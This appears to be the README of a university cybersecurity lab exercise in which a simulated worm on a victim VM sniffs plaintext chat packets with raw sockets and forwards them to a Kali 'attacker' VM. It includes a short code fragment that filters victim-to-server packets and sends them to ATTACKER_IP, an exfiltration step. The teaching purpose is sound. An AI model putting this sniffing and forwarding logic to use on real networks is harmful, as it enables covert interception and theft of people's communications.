# CpE 3251 - Exercise 0: Worm Exfiltration & Sniffing

This repository contains a cybersecurity simulation developed for the **CpE 3151** curriculum. It demonstrates how a machine compromised by a "worm" can capture and exfiltrate plaintext chat traffic across a local network using raw sockets.

## 🏗️ System Architecture

The simulation is built across three distinct environments (Virtual Machines) on the same subnet:

* **Client (Victim - Ubuntu):** The compromised host running the chat application and the background worm.
* **Server (Ubuntu):** The legitimate destination for the client's messages.
* **Attacker (Kali Linux):** The command-and-control (C2) center that listens for and displays exfiltrated data.

## 📂 File Descriptions

| File | Purpose |
| :--- | :--- |
| `client-debug.py` | Legitimate chat client used by the victim to send messages. |
| `server-debug.py` | Chat server that handles bidirectional plaintext communication. |
| `worm-sniffer.py` | Malicious sniffer that captures packets and forwards them to the Attacker. |
| `sniffer-receiver.py` | Listener script run by the Attacker to view intercepted data. |

---

## 🛠️ Technical Implementation

### Raw Socket Sniffing
The worm utilizes `socket.AF_PACKET` with `socket.SOCK_RAW` to capture data at the driver level. This allows the script to see the entire Ethernet frame, including IP and TCP/UDP headers.


### Exfiltration Logic
To ensure the Attacker specifically sees data sent **by the victim** (client-side sniffing), the worm filters for packets where the victim's IP is the source and the server's IP is the destination:

```python
# Updated Filter Logic in worm-sniffer.py
# Filters for packets where the Victim is the Sender and the Server is the Receiver
if protocol in protocol_dict and source_addr == VICTIM_IP and dest_addr == SERVER_IP:
    # Extract Layer 4 data and forward to Attacker
    forward_sock.sendto(log_entry, (ATTACKER_IP, ATTACKER_PORT))
